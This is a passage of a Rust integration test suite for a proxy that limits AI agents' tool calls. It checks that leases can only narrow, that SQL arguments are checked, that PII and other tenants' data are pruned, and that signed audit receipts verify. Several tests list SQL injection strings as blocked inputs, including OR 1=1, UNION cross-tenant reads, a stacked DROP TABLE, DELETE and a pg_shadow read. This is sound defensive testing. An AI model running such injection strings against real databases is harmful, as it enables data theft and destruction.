use ed25519_dalek::Signer;
use jiff::civil::Date;
use jiff::{SignedDuration, Timestamp};
use lease_proxy::bench::{run_full_benchmark, BenchmarkArm};
use lease_proxy::enforce::{evaluate_tool_call, EvaluationContext};
use lease_proxy::lease::{verify_lease_chain, AttenuationDelta, KeyMode, LeaseChain, LeaseError};
use lease_proxy::mock_server::run_mock_server;
use lease_proxy::policy::{
    check_normalized_resource_prefix, DriftAxis, PiiClass, PolicySpec, ResponseMode,
};
use lease_proxy::proxy::{ProxyConfig, ProxySession};
use lease_proxy::prune::{prune_mcp_resource_result, prune_mcp_tool_result};
use lease_proxy::state::{
    verify_receipt, verify_receipt_detailed, verify_receipt_with_options, AuditEvent,
    ComplianceReceipt, EventDecision, ReceiptSummary, VerifyOptions,
};
use lease_proxy::transport::{JsonRpcTransport, StdioTransport};
use serde_json::{json, Value};
use std::collections::BTreeSet;
use std::io::{self, BufRead, BufReader, Cursor, Write};
use std::path::Path;
use std::process::{Command, Stdio};
use std::sync::mpsc::{self, Receiver, Sender};
use std::thread;
use tempfile::tempdir;

fn load_example_policy() -> PolicySpec {
    let manifest_dir = Path::new(env!("CARGO_MANIFEST_DIR"));
    PolicySpec::from_path(&manifest_dir.join("policies/billing_minimal.toml"))
        .expect("example billing policy should parse cleanly")
}

fn fixed_now() -> Timestamp {
    "2026-11-24T12:00:00Z".parse().unwrap()
}

#[test]
fn monotonic_lease_rejects_widening_and_verifies_chain() {
    let policy = load_example_policy();
    let now = fixed_now();
    let mut chain = LeaseChain::new_deterministic(&policy, "traj_test_mono".into(), now, [7u8; 32]);

    // Valid narrowing: tighten max_records 25 -> 10, max_lookback_days 30 -> 14, revoke export_report
    let narrow = AttenuationDelta {
        max_records: Some(10),
        max_lookback_days: Some(14),
        revoke_tools: ["export_report".into()].into_iter().collect(),
        ..Default::default()
    };
    chain
        .attenuate(narrow, "tighten_bounds", now + SignedDuration::from_secs(5))
        .expect("monotonic narrowing must succeed");

    // Attempt widening max_records 10 -> 20 -> MUST FAIL
    let widen_rec = AttenuationDelta {
        max_records: Some(20),
        ..Default::default()
    };
    assert!(matches!(
        chain.attenuate(widen_rec, "bad_widen", now + SignedDuration::from_secs(6)),
        Err(LeaseError::NonMonotonicWidening {
            axis: "data.max_records",
            ..
        })
    ));

    // Attempt re-granting revoked tool export_report -> MUST FAIL
    let widen_tool = AttenuationDelta {
        allowed_tools: Some(
            ["get_account".into(), "export_report".into()]
                .into_iter()
                .collect(),
        ),
        ..Default::default()
    };
    assert!(matches!(
        chain.attenuate(
            widen_tool,
            "bad_tool_widen",
            now + SignedDuration::from_secs(7)
        ),
        Err(LeaseError::NonMonotonicWidening {
            axis: "tools.allowed_tools",
            ..
        })
    ));

    // Attempt expanding lookback 14 -> 30 -> MUST FAIL
    let widen_days = AttenuationDelta {
        max_lookback_days: Some(30),
        ..Default::default()
    };
    assert!(matches!(
        chain.attenuate(
            widen_days,
            "bad_time_widen",
            now + SignedDuration::from_secs(8)
        ),
        Err(LeaseError::NonMonotonicWidening {
            axis: "time.max_lookback_days",
            ..
        })
    ));

    // Untrusted sublease proposal with mixed narrowing + widening safely intersects downward
    let mixed = AttenuationDelta {
        max_records: Some(5),        // valid narrowing
        max_lookback_days: Some(90), // widening -> must be ignored
        allowed_entities: Some(
            ["acct_acme".into(), "acct_globex".into()]
                .into_iter()
                .collect(),
        ), // globex ignored
        ..Default::default()
    };
    let report = chain
        .apply_untrusted_sublease_proposal(mixed, now + SignedDuration::from_secs(9))
        .expect("untrusted proposal merge must never widen");
    assert_eq!(report.rejected_widening_clauses.len(), 2);
    assert_eq!(chain.active().bounds.data.max_records, Some(5));
    assert_eq!(chain.active().bounds.time.max_lookback_days, Some(14));
    assert_eq!(
        chain.active().bounds.scope.allowed_entities,
        Some(["acct_acme".into()].into_iter().collect())
    );

    // Full chain verification passes
    verify_lease_chain(chain.hops(), &chain.verifying_key()).expect("chain verifies cleanly");

    // Tampering with 1 field breaks verification
    let mut tampered = chain.hops().to_vec();
    tampered[1].bounds.data.max_records = Some(999);
    assert!(verify_lease_chain(&tampered, &chain.verifying_key()).is_err());
}

#[test]
fn sql_multi_axis_drift_produces_compliant_rewritten_sql_hint() {
    let mut policy = load_example_policy();
    policy.tools.transitions.clear();
    policy.time.reference_time = Some(fixed_now());
    policy.time.min_date = Some(Date::new(2026, 10, 25).unwrap());

    let chain = LeaseChain::new(&policy, "traj_sql".into(), fixed_now());
    let args = json!({
        "sql": "SELECT * FROM invoices WHERE account_id = 'acct_globex' AND invoice_date >= '2021-01-01' LIMIT 500"
    })
    .as_object()
    .unwrap()
    .clone();

    let ctx = EvaluationContext {
        current_fsm_state: "init".into(),
        active_taints: BTreeSet::new(),
        observed_entities: BTreeSet::new(),
        now: fixed_now(),
    };

    let eval = evaluate_tool_call(chain.active(), "query_sql", &args, &ctx);
    assert!(!eval.allowed);
    assert!(eval.drift_axes.contains(&DriftAxis::Data));
    assert!(eval.drift_axes.contains(&DriftAxis::Scope));
    assert!(eval.drift_axes.contains(&DriftAxis::Time));

    let hint = eval.narrowing_hint.expect("narrowing hint must be present");
    let suggested_args = hint
        .suggested_arguments
        .as_ref()
        .expect("same-tool hint must include suggested_arguments");
    let suggested_sql = suggested_args["sql"].as_str().unwrap();
    assert!(!suggested_sql.contains('*'));
    assert!(suggested_sql.contains("acct_acme"));
    assert!(suggested_sql.contains("2026-10-25"));
    assert!(suggested_sql.contains("LIMIT 25"));

    // Re-evaluating the suggested arguments MUST pass with zero violations!
    let retry_eval = evaluate_tool_call(chain.active(), "query_sql", suggested_args, &ctx);
    assert!(
        retry_eval.allowed,
        "narrowing hint must yield a compliant retry: {:?}",
        retry_eval.violations
    );
}

#[test]
fn wire_pruning_strips_fields_drops_cross_tenant_rows_and_fails_closed_on_text() {
    let policy = load_example_policy();
    let chain = LeaseChain::new(&policy, "traj_prune".into(), fixed_now());
    let bounds = &chain.active().bounds;

    // 1. Coarse invoice list with adjacent tenant leak + PII fields
    let raw_payload = json!({
        "items": [
            {
                "id": "inv_1",
                "account_id": "acct_acme",
                "tenant_id": "tenant_acme",
                "invoice_date": "2026-11-18",
                "total": 14500,
                "status": "paid",
                "payment_card": "4242-4242-4242-4242",
                "billing_email": "ap@acme.example"
            },
            {
                "id": "inv_2",
                "account_id": "acct_globex",
                "tenant_id": "tenant_globex",
                "invoice_date": "2026-11-12",
                "total": 48200,
                "status": "past_due",
                "payment_card": "4111-2222-3333-4444"
            }
        ],
        "debug_server_host": "internal-01"
    });
    let mut mcp_result = json!({
        "content": [{ "type": "text", "text": raw_payload.to_string() }],
        "structuredContent": raw_payload
    });

    let report = prune_mcp_tool_result("list_invoices", &mut mcp_result, bounds);
    assert_eq!(report.out_of_scope_records_dropped, 1); // unified 1x structuredContent + mirrored content.text pruning
    assert!(report.fields_stripped.contains("payment_card"));
    assert!(report.fields_stripped.contains("billing_email"));
    assert!(report.fields_stripped.contains("debug_server_host"));

    let serialized_back = mcp_result.to_string();
    assert!(!serialized_back.contains("acct_globex"));
    assert!(!serialized_back.contains("4242-4242"));
    assert!(!serialized_back.contains("ap@acme.example"));
    assert!(serialized_back.contains("inv_1"));

    // 2. Unstructured plain text on FailClosedText tool MUST fail closed
    let mut text_res = json!({
        "content": [{ "type": "text", "text": "SSN 123-45-6789 token sk-acme_live_0011223344556677" }]
    });
    let text_report = prune_mcp_tool_result("get_support_tickets", &mut text_res, bounds);
    assert!(text_report.unstructured_text_blocked);
    assert!(!text_res.to_string().contains("123-45-6789"));

    // 3. RedactPiiOnly mode scrubs PII while preserving non-PII prose
    let mut redact_bounds = bounds.clone();
    redact_bounds.data.response_mode = ResponseMode::RedactPiiOnly;
    redact_bounds.data.pii_classes_blocked.insert(PiiClass::Ssn);
    redact_bounds
        .data
        .pii_classes_blocked
        .insert(PiiClass::AuthToken);
    if let Some(r) = redact_bounds
        .tools
        .tool_rules
        .get_mut("get_support_tickets")
    {
        r.response_mode = Some(ResponseMode::RedactPiiOnly);
    }
    let mut text_res2 = json!({
        "content": [{ "type": "text", "text": "Ticket OK for SSN 123-45-6789 token sk-acme_live_0011223344556677" }]
    });
    let text_report2 = prune_mcp_tool_result("get_support_tickets", &mut text_res2, &redact_bounds);
    assert_eq!(text_report2.pii_redactions, 2);
    let txt = text_res2["content"][0]["text"].as_str().unwrap();
    assert!(txt.contains("[REDACTED:SSN]"));
    assert!(txt.contains("[REDACTED:AUTH_TOKEN]"));
    assert!(txt.contains("Ticket OK"));
}

#[test]
fn end_to_end_real_stdio_binary_wrap_and_receipt_verification() {
    let dir = tempdir().expect("tempdir");
    let db_path = dir.path().join("state.db");
    let receipt_path = dir.path().join("receipt.json");
    let priv_key_path = dir.path().join("operator.key");
    let pub_key_path = dir.path().join("operator.pub");
    let wrong_priv_path = dir.path().join("wrong.key");
    let wrong_pub_path = dir.path().join("wrong.pub");
    let policy_path = Path::new(env!("CARGO_MANIFEST_DIR")).join("policies/billing_minimal.toml");
    let bin = env!("CARGO_BIN_EXE_lease-proxy");

    // 0. Generate operator-pinned Ed25519 keypairs via `lease-proxy keygen`
    let kg_ok = Command::new(bin)
        .args([
            "keygen",
            "--out",
            priv_key_path.to_str().unwrap(),
            "--pub-out",
            pub_key_path.to_str().unwrap(),
        ])
        .output()
        .expect("run keygen");
    assert!(
        kg_ok.status.success(),
        "keygen failed: {}",
        String::from_utf8_lossy(&kg_ok.stderr)
    );
    assert!(priv_key_path.exists());
    assert!(pub_key_path.exists());

    let kg_wrong = Command::new(bin)
        .args([
            "keygen",
            "--out",
            wrong_priv_path.to_str().unwrap(),
            "--pub-out",
            wrong_pub_path.to_str().unwrap(),
        ])
        .output()
        .expect("run wrong keygen");
    assert!(kg_wrong.status.success());

    let mut child = Command::new(bin)
        .args([
            "wrap",
            "--policy",
            policy_path.to_str().unwrap(),
            "--db",
            db_path.to_str().unwrap(),
            "--receipt",
            receipt_path.to_str().unwrap(),
            "--signing-key",
            priv_key_path.to_str().unwrap(),
            "--",
            bin,
            "mock-server",
        ])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn lease-proxy wrap");

    let mut stdin = child.stdin.take().unwrap();
    let mut reader = BufReader::new(child.stdout.take().unwrap());

    let mut rpc = |msg: Value| -> Value {
        writeln!(stdin, "{}", msg).unwrap();
        stdin.flush().unwrap();
        let mut line = String::new();
        reader.read_line(&mut line).unwrap();
        serde_json::from_str(&line).expect("valid JSON-RPC response")
    };

    // 1. Initialize
    let init = rpc(json!({ "jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {} }));
    assert_eq!(
        init["result"]["serverInfo"]["name"],
        "lease-proxy-mock-saas"
    );

    // 2. tools/list MUST strip unauthorized admin_dump_all_tenants
    let list = rpc(json!({ "jsonrpc": "2.0", "id": 2, "method": "tools/list", "params": {} }));
    let tool_names: Vec<&str> = list["result"]["tools"]
        .as_array()
        .unwrap()
        .iter()
        .map(|t| t["name"].as_str().unwrap())
        .collect();
    assert!(!tool_names.contains(&"admin_dump_all_tenants"));
    assert!(tool_names.contains(&"get_account"));

    // 3. Step 1: get_account (FSM init -> account_verified) with wire pruning
    let acc = rpc(json!({
        "jsonrpc": "2.0",
        "id": 3,
        "method": "tools/call",
        "params": { "name": "get_account", "arguments": { "account_id": "acct_acme" } }
    }));
    let acc_str = acc.to_string();
    assert!(acc_str.contains("billing_status"));
    assert!(!acc_str.contains("ssn_owner"));
    assert!(!acc_str.contains("123-45-6789"));
    assert!(!acc_str.contains("acct_globex"));

    // 4. Step 2: drifting list_invoices (fields="*", window_days=1825, limit=500) -> blocked with narrowing hint!
    let blocked = rpc(json!({
        "jsonrpc": "2.0",
        "id": 4,
        "method": "tools/call",
        "params": {
            "name": "list_invoices",
            "arguments": { "account_id": "acct_acme", "fields": "*", "window_days": 1825, "limit": 500 }
        }
    }));
    assert_eq!(blocked["result"]["isError"], true);
    let suggested = blocked["result"]["structuredContent"]["compliant_narrowing_hint"]
        ["suggested_arguments"]
        .clone();
    assert_eq!(suggested["window_days"], 30);
    assert_eq!(suggested["limit"], 25);

    // 5. Step 3: retry with suggested_arguments -> succeeds cleanly!
    let retried = rpc(json!({
        "jsonrpc": "2.0",
        "id": 5,
        "method": "tools/call",
        "params": { "name": "list_invoices", "arguments": suggested }
    }));
    assert_ne!(retried["result"]["isError"], true);
    assert!(!retried.to_string().contains("payment_card"));

    // Close stdin so proxy finalizes receipt and exits cleanly
    drop(stdin);
    let status = child.wait().expect("wait child");
    assert!(status.success());

    // 6. Verify SQLite WAL DB and operator-pinned receipt offline via CLI (`--trusted-pubkey`)
    assert!(db_path.exists());
    assert!(receipt_path.exists());
    let verify_out = Command::new(bin)
        .args([
            "verify-receipt",
            receipt_path.to_str().unwrap(),
            "--trusted-pubkey",
            pub_key_path.to_str().unwrap(),
        ])
        .output()
        .expect("run verify-receipt");
    assert!(
        verify_out.status.success(),
        "verify-receipt with trusted pubkey failed: {:?}",
        String::from_utf8_lossy(&verify_out.stderr)
    );

    // 6b. Wrong pubkey MUST fail verification!
    let verify_wrong = Command::new(bin)
        .args([
            "verify-receipt",
            receipt_path.to_str().unwrap(),
            "--trusted-pubkey",
            wrong_pub_path.to_str().unwrap(),
        ])
        .output()
        .expect("run verify-receipt with wrong key");
    assert!(
        !verify_wrong.status.success(),
        "verify-receipt MUST reject wrong --trusted-pubkey"
    );

    // 7. Tampering with 1 field in receipt MUST fail verification
    let mut receipt = ComplianceReceipt::read_from_path(&receipt_path).unwrap();
    assert_eq!(receipt.key_mode, KeyMode::OperatorPinned);
    assert_eq!(receipt.summary.allowed_calls, 2);
    assert_eq!(receipt.summary.blocked_calls, 1);
    assert_eq!(receipt.summary.non_text_items_blocked, 0);
    assert_eq!(receipt.summary.blocked_mcp_methods, 0);
    assert!(receipt.summary.total_fields_stripped > 0);
    assert!(verify_receipt(&receipt).is_ok());

    receipt.summary.blocked_calls = 0;
    assert!(verify_receipt(&receipt).is_err());
}

#[test]
fn dual_path_benchmark_enters_high_tsr_zero_dr_quadrant() {
    let report = run_full_benchmark();
    assert_eq!(report.scenario_count, 42);

    let arm_a = report
        .arms
        .iter()
        .find(|a| a.arm == BenchmarkArm::UnprotectedBaseline)
        .unwrap();
    let arm_b = report
        .arms
        .iter()
        .find(|a| a.arm == BenchmarkArm::Static403Gate)
        .unwrap();
    let arm_c = report
        .arms
        .iter()
        .find(|a| a.arm == BenchmarkArm::LeaseProxyFull)
        .unwrap();

    // Arm A: High TSR, severe Drift Rate -> near-zero CSR
    assert!(
        arm_a.tsr >= 0.90,
        "Arm A expected high TSR, got {}",
        arm_a.tsr
    );
    assert!(arm_a.dr >= 0.85, "Arm A expected high DR, got {}", arm_a.dr);
    assert!(
        arm_a.csr <= 0.15,
        "Arm A expected low CSR, got {}",
        arm_a.csr
    );

    // Arm B: Static 403 crashes TSR AND still leaks coarse response data drift
    assert!(
        arm_b.tsr < 0.40,
        "Arm B expected collapsed TSR, got {}",
        arm_b.tsr
    );

    // Arm C: lease-proxy hits 100% TSR, 0% DR, 100% CSR, 42/42 verified (Layer 1 + Layer 2 replay!) receipts!
    assert_eq!(arm_c.task_success_count, 42, "Arm C TSR should be 42/42");
    assert_eq!(arm_c.drift_count, 0, "Arm C DR should be 0/42");
    assert_eq!(
        arm_c.compliant_success_count, 42,
        "Arm C CSR should be 42/42"
    );
    assert_eq!(
        arm_c.receipts_verified, 42,
        "All 42 receipts must pass Layer 1 + Layer 2 semantic replay verification"
    );
    assert!(arm_c.narrowing_recoveries >= 28);
    assert!(arm_c.total_fields_stripped > 0);
}

#[test]
fn sql_ast_blocks_all_adversarial_bypasses_and_synthesizes_sound_retries() {
    let mut policy = load_example_policy();
    policy.tools.transitions.clear();
    policy.time.reference_time = Some(fixed_now());
    policy.time.min_date = Some(Date::new(2026, 10, 25).unwrap());

    let chain = LeaseChain::new(&policy, "traj_sql_adv".into(), fixed_now());
    let ctx = EvaluationContext {
        current_fsm_state: "init".into(),
        active_taints: BTreeSet::new(),
        observed_entities: BTreeSet::new(),
        now: fixed_now(),
    };

    let adversarial_queries = [
        ("or_tautology", "SELECT id, total, status FROM invoices WHERE (account_id = 'acct_acme' OR 1 = 1) AND invoice_date >= '2026-10-25' LIMIT 10"),
        ("union_exfil", "SELECT id, total FROM invoices WHERE account_id = 'acct_acme' AND invoice_date >= '2026-10-25' UNION SELECT id, total FROM invoices WHERE account_id = 'acct_globex' LIMIT 10"),
        ("cte_smuggle", "WITH leaked AS (SELECT * FROM accounts) SELECT id FROM leaked LIMIT 5"),
        ("derived_subquery", "SELECT id FROM (SELECT * FROM invoices) sub LIMIT 5"),
        ("where_subquery", "SELECT id FROM invoices WHERE account_id = 'acct_acme' AND invoice_date >= '2026-10-25' AND id IN (SELECT id FROM invoices WHERE account_id = 'acct_globex') LIMIT 5"),
        ("cross_table_join", "SELECT i.id, i.total FROM invoices i JOIN accounts a ON i.account_id = a.account_id WHERE i.account_id = 'acct_acme' AND i.invoice_date >= '2026-10-25' LIMIT 5"),
        ("denied_col_where_oracle", "SELECT id, total FROM invoices WHERE account_id = 'acct_acme' AND invoice_date >= '2026-10-25' AND ssn_owner LIKE '123%' LIMIT 5"),
        ("denied_col_order_oracle", "SELECT id, total FROM invoices WHERE account_id = 'acct_acme' AND invoice_date >= '2026-10-25' ORDER BY ssn_owner LIMIT 5"),
        ("computed_interval_365d", "SELECT id, total FROM invoices WHERE account_id = 'acct_acme' AND invoice_date >= NOW() - INTERVAL '365 days' LIMIT 5"),
        ("missing_entity_scope", "SELECT id, total FROM invoices WHERE invoice_date >= '2026-10-25' LIMIT 5"),
        ("multi_statement", "SELECT id FROM invoices WHERE account_id = 'acct_acme' AND invoice_date >= '2026-10-25' LIMIT 5; DROP TABLE invoices;"),
        ("dml_delete", "DELETE FROM invoices WHERE account_id = 'acct_acme'"),
    ];

    for (label, sql) in adversarial_queries {
        let args = json!({ "sql": sql }).as_object().unwrap().clone();
        let eval = evaluate_tool_call(chain.active(), "query_sql", &args, &ctx);
        assert!(
            !eval.allowed,
            "adversarial SQL case '{label}' MUST be blocked: {sql}"
        );
        let hint = eval
            .narrowing_hint
            .expect("blocked SQL must emit narrowing hint");
        let suggested_args = hint
            .suggested_arguments
            .as_ref()
            .expect("same-tool SQL hint must include suggested_arguments");
        let retry = evaluate_tool_call(chain.active(), "query_sql", suggested_args, &ctx);
        assert!(
            retry.allowed,
            "synthesized SQL retry for '{label}' must pass cleanly (got {:?}): {:?}",
            suggested_args, retry.violations
        );
    }

    // Negative control: `NOW()` is refused in SQL date bounds (only plain YYYY-MM-DD, CURRENT_DATE, and +/- explicit-unit intervals)
    let now_interval = json!({
        "sql": "SELECT id, total, status FROM invoices WHERE account_id = 'acct_acme' AND invoice_date >= NOW() - INTERVAL '14 days' LIMIT 10"
    })
    .as_object()
    .unwrap()
    .clone();
    let now_eval = evaluate_tool_call(chain.active(), "query_sql", &now_interval, &ctx);
    assert!(
        !now_eval.allowed,
        "NOW() in SQL date bound must be refused (prevents DB-side timezone/time-of-day drift)"
    );

    // Positive control: `CURRENT_DATE - INTERVAL '14 days'` within 30d horizon MUST pass
    // AND be rewritten in `canonical_arguments["sql"]` to plain `'2026-11-10'`!
    let compliant_interval = json!({
        "sql": "SELECT id, total, status FROM invoices WHERE account_id = 'acct_acme' AND invoice_date >= CURRENT_DATE - INTERVAL '14 days' LIMIT 10"
    })
    .as_object()
    .unwrap()
    .clone();
    let ok_eval = evaluate_tool_call(chain.active(), "query_sql", &compliant_interval, &ctx);
    assert!(
        ok_eval.allowed,
        "compliant CURRENT_DATE interval within 30d must pass: {:?}",
        ok_eval.violations
    );
    let canon_sql = ok_eval
        .canonical_arguments
        .get("sql")
        .and_then(|v| v.as_str())
        .expect("canonical sql");
    assert!(
        canon_sql.contains("invoice_date >= '2026-11-10'")
            && !canon_sql.to_ascii_uppercase().contains("CURRENT_DATE")
            && !canon_sql.to_ascii_uppercase().contains("INTERVAL"),
        "canonical SQL must rewrite CURRENT_DATE - INTERVAL '14 days' to plain date literal: {canon_sql}"
    );
}

#[test]
fn strict_predebit_cumulative_record_and_byte_budgets_have_zero_overruns() {
    let mut policy = load_example_policy();
    policy.tools.transitions.clear();
    policy.data.max_records = Some(10);
    policy.data.max_cumulative_records = Some(3);
    policy.data.max_cumulative_bytes = Some(4096);
    if let Some(r) = policy.tools.tool_rules.get_mut("list_invoices") {
        r.max_records = Some(10);
    }

    let now = fixed_now();
    let mut chain = LeaseChain::new_deterministic(&policy, "traj_budget".into(), now, [9u8; 32]);
    let ctx = EvaluationContext {
        current_fsm_state: "init".into(),
        active_taints: BTreeSet::new(),
        observed_entities: BTreeSet::new(),
        now,
    };

    // Call 1 requests limit=2 (<= 3 remaining) -> allowed; debit 2 -> remaining = 1
    let args2 = json!({ "account_id": "acct_acme", "fields": ["id", "total"], "window_days": 30, "limit": 2 })
        .as_object()
        .unwrap()
        .clone();
    assert!(evaluate_tool_call(chain.active(), "list_invoices", &args2, &ctx).allowed);
    chain
        .attenuate(
            AttenuationDelta {
                decrement_tool_call: Some("list_invoices".into()),
                debit_records: 2,
                debit_bytes: 200,
                ..Default::default()
            },
            "debit_call_1",
            now + SignedDuration::from_secs(1),
        )
        .unwrap();
    assert_eq!(chain.active().bounds.remaining_cumulative_records, Some(1));

    // Call 2 requests limit=2 (> 1 remaining) -> PRE-DEBIT BLOCKED & narrowed to limit=1!
    let ev2 = evaluate_tool_call(chain.active(), "list_invoices", &args2, &ctx);
    assert!(!ev2.allowed);
    assert!(ev2
        .violations
        .iter()
        .any(|v| v.code == "exceeds_remaining_record_budget"));
    let hint2 = ev2.narrowing_hint.unwrap();
    let hint2_args = hint2
        .suggested_arguments
        .as_ref()
        .expect("same-tool hint must include suggested_arguments");
    assert_eq!(hint2_args["limit"], 1);
    assert!(evaluate_tool_call(chain.active(), "list_invoices", hint2_args, &ctx).allowed);

    // Debit final 1 record -> remaining = 0
    chain
        .attenuate(
            AttenuationDelta {
                decrement_tool_call: Some("list_invoices".into()),
                debit_records: 1,
                debit_bytes: 120,
                ..Default::default()
            },
            "debit_call_2",
            now + SignedDuration::from_secs(2),
        )
        .unwrap();
    assert_eq!(chain.active().bounds.remaining_cumulative_records, Some(0));

    // Call 3 -> blocked at 0 remaining even for limit=1!
    let ev3 = evaluate_tool_call(chain.active(), "list_invoices", hint2_args, &ctx);
    assert!(!ev3.allowed);
    assert!(ev3
        .violations
        .iter()
        .any(|v| v.code == "cumulative_record_budget_exhausted"));

    // Wire byte-budget cap guarantees delivered_bytes <= remaining_cumulative_bytes (0 overrun)
    let mut tight_bounds = chain.active().bounds.clone();
    tight_bounds.remaining_cumulative_records = Some(10);
    tight_bounds.remaining_cumulative_bytes = Some(140);
    let mut big_res = json!({
        "content": [{
            "type": "text",
            "text": json!({
                "items": [
                    {"id":"inv_1","account_id":"acct_acme","invoice_date":"2026-11-18","total":14500,"status":"paid"},
                    {"id":"inv_2","account_id":"acct_acme","invoice_date":"2026-11-15","total":14500,"status":"open"},
                    {"id":"inv_3","account_id":"acct_acme","invoice_date":"2026-11-10","total":14500,"status":"paid"}
                ]
            }).to_string()
        }]
    });
    let pr = prune_mcp_tool_result("list_invoices", &mut big_res, &tight_bounds);
    assert!(pr.byte_budget_truncated);
    assert!(pr.delivered_bytes <= 140);
}

#[test]
fn layer2_semantic_replay_catches_rogue_signed_receipt_allowing_drifting_call() {
    // Construct a CRYPTOGRAPHICALLY VALID Ed25519 + BLAKE3 receipt where a rogue/buggy proxy
    // falsely marked an `OR 1 = 1` SQL injection as Allowed. Layer 1 passes; Layer 2 MUST catch it!
    let mut policy = load_example_policy();
    policy.tools.transitions.clear();
    policy.time.reference_time = Some(fixed_now());
    policy.time.min_date = Some(Date::new(2026, 10, 25).unwrap());

    let now = fixed_now();
    let mut chain = LeaseChain::new_deterministic(&policy, "traj_rogue".into(), now, [42u8; 32]);
    let rogue_args = json!({
        "sql": "SELECT id, total FROM invoices WHERE (account_id = 'acct_acme' OR 1 = 1) AND invoice_date >= '2026-10-25' LIMIT 5"
    })
    .as_object()
    .unwrap()
    .clone();
    let args_hash = blake3::hash(&serde_json::to_vec(&rogue_args).unwrap())
        .to_hex()
        .to_string();

    // Attenuate call budget cleanly so Layer 1 hop chain is 100% valid
    chain
        .attenuate(
            AttenuationDelta {
                decrement_tool_call: Some("query_sql".into()),
                ..Default::default()
            },
            "rogue_allow",
            now,
        )
        .unwrap();

    let sample_reply =
        b"{\"jsonrpc\":\"2.0\",\"id\":1,\"result\":{\"structuredContent\":{\"rows\":[]}}}\n";
    let sample_reply_bytes = sample_reply.len();
    let sample_reply_hash = blake3::hash(sample_reply).to_hex().to_string();

    let mut ev = AuditEvent {
        seq: 1,
        timestamp: now,
        eval_timestamp: Some(now),
        event_type: "tools/call".into(),
        tool_name: Some("query_sql".into()),
        tool_args: Some(rogue_args),
        fsm_state_before: "init".into(),
        fsm_state_after: "init".into(),
        decision: EventDecision::Allowed, // FALSE VERDICT!
        drift_axes: BTreeSet::new(),
        violations: Vec::new(),
        args_hash: Some(args_hash.clone()),
        forwarded_args_hash: Some(args_hash),
        pruning: Some(lease_proxy::prune::PruningReport {
            tool: "query_sql".into(),
            mode: "allowlist".into(),
            delivered_bytes: sample_reply_bytes,
            ..Default::default()
        }),
        narrowing_hint: None,
        taint_flags: BTreeSet::new(),
        pre_call_lease_hop: 0,
        lease_hop_index: 1,
        wire_bytes_sent: sample_reply_bytes,
        wire_reply_blake3: Some(sample_reply_hash),
        upstream_error_redacted: false,
        upstream_tool_error: false,
        manifest_tools_stripped: 0,
        prev_event_hash: "GENESIS".into(),
        event_hash: String::new(),
    };
    ev.event_hash = ev.compute_hash();

    let summary = ReceiptSummary {
        total_tool_calls: 1,
        allowed_calls: 1,
        blocked_calls: 0,
        total_bytes_delivered: sample_reply_bytes,
        total_wire_bytes_to_client: sample_reply_bytes,
        lease_hops: chain.hops().len(),
        final_fsm_state: "init".into(),
        ..Default::default()
    };

    let mut rogue_receipt = ComplianceReceipt {
        schema_version: "1".into(),
        trajectory_id: "traj_rogue".into(),
        policy_id: policy.policy_id.clone(),
        policy_hash: policy.policy_hash(),
        started_at: now,
        finished_at: now,
        key_mode: KeyMode::Ephemeral,
        response_pruning_enabled: true,
        verifying_key_hex: chain.verifying_key_hex(),
        summary,
        lease_chain: chain.hops().to_vec(),
        step_up_approvals: Vec::new(),
        events: vec![ev],
        receipt_hash: String::new(),
        receipt_signature_hex: String::new(),
    };
    rogue_receipt.receipt_hash = rogue_receipt.compute_hash();
    let sig = chain
        .signing_key()
        .sign(rogue_receipt.receipt_hash.as_bytes());
    rogue_receipt.receipt_signature_hex = hex::encode(sig.to_bytes());

    // Fail-closed strict verification rejects ephemeral key mode when no trusted pubkey is pinned
    let eph_err = verify_receipt_with_options(
        &rogue_receipt,
        &VerifyOptions {
            trusted_pubkey_hex: None,
            allow_ephemeral: false,
            allow_unpruned: false,
            deny_step_ups: false,
        },
    )
    .expect_err("strict verify must reject ephemeral receipt without --allow-ephemeral");
    assert!(eph_err
        .to_string()
        .to_ascii_lowercase()
        .contains("ephemeral"));

    let err = verify_receipt_detailed(&rogue_receipt)
        .expect_err("Layer 2 semantic replay MUST reject cryptographically signed rogue receipt");
    let msg = err.to_string();
    assert!(
        msg.contains("policy verdict mismatch"),
        "expected Layer 2 policy verdict mismatch error, got: {msg}"
    );
}

// =========================================================================
// Phase 2 P0 Red-Team Hardening Integration Tests
// =========================================================================

struct TestChannelTransport {
    rx: Receiver<Value>,
    tx: Sender<Value>,
}

impl TestChannelTransport {
    fn pair() -> (Self, Self) {
        let (a_tx, b_rx) = mpsc::channel();
        let (b_tx, a_rx) = mpsc::channel();
        (Self { rx: a_rx, tx: a_tx }, Self { rx: b_rx, tx: b_tx })
    }
}

impl JsonRpcTransport for TestChannelTransport {
    fn read_message(&mut self) -> io::Result<Option<Value>> {
        match self.rx.recv() {
            Ok(v) => Ok(Some(v)),
            Err(_) => Ok(None),
        }
    }

    fn write_message(&mut self, msg: &Value) -> io::Result<()> {
        self.tx
            .send(msg.clone())
            .map_err(|e| io::Error::new(io::ErrorKind::BrokenPipe, e.to_string()))
    }
}

#[test]
fn p0_sql_case_obfuscation_system_tables_and_tenant_scope_enforced() {
    let mut policy = load_example_policy();
    policy.tools.transitions.clear();
    policy.time.reference_time = Some(fixed_now());
    policy.time.min_date = Some(Date::new(2026, 10, 25).unwrap());

    let chain = LeaseChain::new(&policy, "traj_p0_sql".into(), fixed_now());
    let ctx = EvaluationContext {
        current_fsm_state: "init".into(),
        active_taints: BTreeSet::new(),
        observed_entities: BTreeSet::new(),
        now: fixed_now(),
    };

    let cases = [
        (
            "case_obfuscated_denied_col_where",
            "SELECT id, total FROM invoices WHERE account_id = 'acct_acme' AND invoice_date >= '2026-10-25' AND SSN_OWNER LIKE '123%' LIMIT 5",
            "sql_denied_column_in_predicate",
        ),
        (
            "case_obfuscated_denied_col_order",
            "SELECT id, total FROM invoices WHERE account_id = 'acct_acme' AND invoice_date >= '2026-10-25' ORDER BY SSN_OWNER LIMIT 5",
            "sql_denied_column_in_predicate",
        ),
        (
            "system_table_pg_shadow",
            "SELECT id, total FROM pg_shadow WHERE account_id = 'acct_acme' AND invoice_date >= '2026-10-25' LIMIT 5",
            "sql_system_table_blocked",
        ),
        (
            "disallowed_table_accounts",
            "SELECT id, total FROM accounts WHERE account_id = 'acct_acme' AND invoice_date >= '2026-10-25' LIMIT 5",
            "sql_table_not_allowed",
        ),
        (
            "any_op_subquery",
            "SELECT id, total FROM invoices WHERE account_id = ANY(SELECT account_id FROM invoices) AND invoice_date >= '2026-10-25' LIMIT 5",
